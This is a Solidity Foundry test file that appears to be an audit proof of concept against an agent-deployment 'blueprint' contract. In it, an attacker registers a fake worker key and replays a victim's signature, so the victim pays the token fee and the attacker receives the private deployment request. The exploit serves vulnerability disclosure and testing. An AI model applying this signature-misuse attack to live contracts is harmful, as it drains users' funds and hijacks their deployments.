// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 victimPk = 0xA11CE;
        address victim = vm.addr(victimPk);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_mistake", 1);

        uint256 cost = 100e18;
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes memory fakeKey = hex"deadbeef";
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(fakeKey);

        bytes memory storedKey = blueprint.getWorkerPublicKey(attacker);
        assertEq(keccak256(storedKey), keccak256(fakeKey), "attacker worker key not registered");

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        (bytes memory signature, address signer) = generateSignature(projectId, base64Proposal, serverURL);
        assertEq(signer, victim, "unexpected signer");

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId,
            base64Proposal,
            attacker,
            serverURL,
            address(mockToken),
            signature
        );

        assertEq(mockToken.balanceOf(victim), victimBefore - cost, "victim was not charged");
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker did not receive private deployment request");
        assertEq(bytes(blueprint.getDeploymentProof(requestID)).length, 0, "proof unexpectedly submitted");
    }
}
